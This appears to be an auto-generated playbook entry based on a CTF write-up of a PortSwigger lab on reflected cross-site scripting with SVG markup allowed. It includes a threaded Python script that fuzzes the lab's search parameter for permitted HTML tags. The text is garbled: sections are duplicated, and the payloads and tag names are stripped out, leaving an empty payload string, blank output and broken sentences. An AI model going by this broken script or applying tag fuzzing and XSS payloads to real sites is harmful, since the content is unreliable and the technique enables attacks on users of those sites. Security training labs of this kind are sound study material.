# Reflected XSS with some SVG markup allowed

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A92B0AFEF7CB6097`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/Cross-Site-Scripting/XSS-19/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-19/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Reflected XSS with some SVG markup allowed! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Reflected XSS with some SVG markup allowed! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★☆☆☆☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Reflected XSS with some SVG markup allowed and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)

## Tools

python

## Phases

### exploitation: Exploitation

Home page: In here, we can see there is a search box. Let's try to inject some JavaScript codes: However, the application blocks us. To see which tags are allowed, we can fuzz it via a python script: Now, we can go to PortSwigger's Cross-site scripting (XSS) cheat sheet to choose which payload work for us. Let's try and tag: This payload looks good. Let's try it: It worked!

```py
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep

def sendRequest(tag):
    payload = f''
    url = f'https://0a89003e042b9254c06b9f6200a2001a.web-security-academy.net/?search={payload}'

    requestResult = requests.get(url)

    if 'Tag is not allowed' not in requestResult.text:
        print(f'[+] Found valid tag: {payload}')

def main():
    # From PortSwigger's Cross-site scripting (XSS) cheat sheet:
    # https://portswigger.net/web-security/cross-site-scripting/cheat-sheet
    listTags = ['a', 'a2', 'abbr', 'acronym', 'address', 'animate', 'animatemotion', 'animatetransform', 'applet', 'area', 'article', 'aside', 'audio', 'audio2', 'b', 'bdi', 'bdo', 'big', 'blink', 'blockquote', 'body', 'br', 'button', 'canvas', 'caption', 'center', 'cite', 'code', 'col', 'colgroup', 'command', 'content', 'custom tags', 'data', 'datalist', 'dd', 'del', 'details', 'dfn', 'dialog', 'dir', 'div', 'dl', 'dt', 'element', 'em', 'embed', 'fieldset', 'figcaption', 'figure', 'font', 'footer', 'form', 'frame', 'frameset', 'h1', 'head', 'header', 'hgroup', 'hr', 'html', 'i', 'iframe', 'iframe2', 'image', 'image2', 'image3', 'img', 'img2', 'input', 'input2', 'input3', 'input4', 'ins', 'kbd', 'keygen', 'label', 'legend', 'li', 'link', 'listing', 'main', 'map', 'mark', 'marquee', 'menu', 'menuitem', 'meta', 'meter', 'multicol', 'nav', 'nextid', 'nobr', 'noembed', 'noframes', 'noscript', 'object', 'ol', 'optgroup', 'option', 'output', 'p', 'param', 'picture', 'plaintext', 'pre', 'progress', 'q', 'rb', 'rp', 'rt', 'rtc', 'ruby', 's', 'samp', 'script', 'section', 'select', 'set', 'shadow', 'slot', 'small', 'source', 'spacer', 'span', 'strike', 'strong', 'style', 'sub', 'summary', 'sup', 'svg', 'table', 'tbody', 'td', 'template', 'textarea', 'tfoot', 'th', 'thead', 'time', 'title', 'tr', 'track', 'tt', 'u', 'ul', 'var', 'video', 'video2', 'wbr', 'xmp']

    for tag in listTags:
        thread = Thread(target=sendRequest, args=(tag,))
        thread.start()
        sleep(0.2)

if __name__ == '__main__':
    main()
```

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Cross-Site-Scripting]
└─# python3 tag_fuzzing.py
[+] Found valid tag: 
[+] Found valid tag: 
[+] Found valid tag: 
[+] Found valid tag:

### exploitation: Exploitation (command 2)

Home page: In here, we can see there is a search box. Let's try to inject some JavaScript codes: However, the application blocks us. To see which tags are allowed, we can fuzz it via a python script: Now, we can go to PortSwigger's Cross-site scripting (XSS) cheat sheet to choose which payload work for us. Let's try and tag: This payload looks good. Let's try it: It worked!

Documented artifact:

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/Cross-Site-Scripting]
└─# python3 tag_fuzzing.py
[+] Found valid tag: 
[+] Found valid tag: 
[+] Found valid tag: 
[+] Found valid tag:

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/Cross-Site-Scripting/XSS-19/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/Cross-Site-Scripting/XSS-19/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
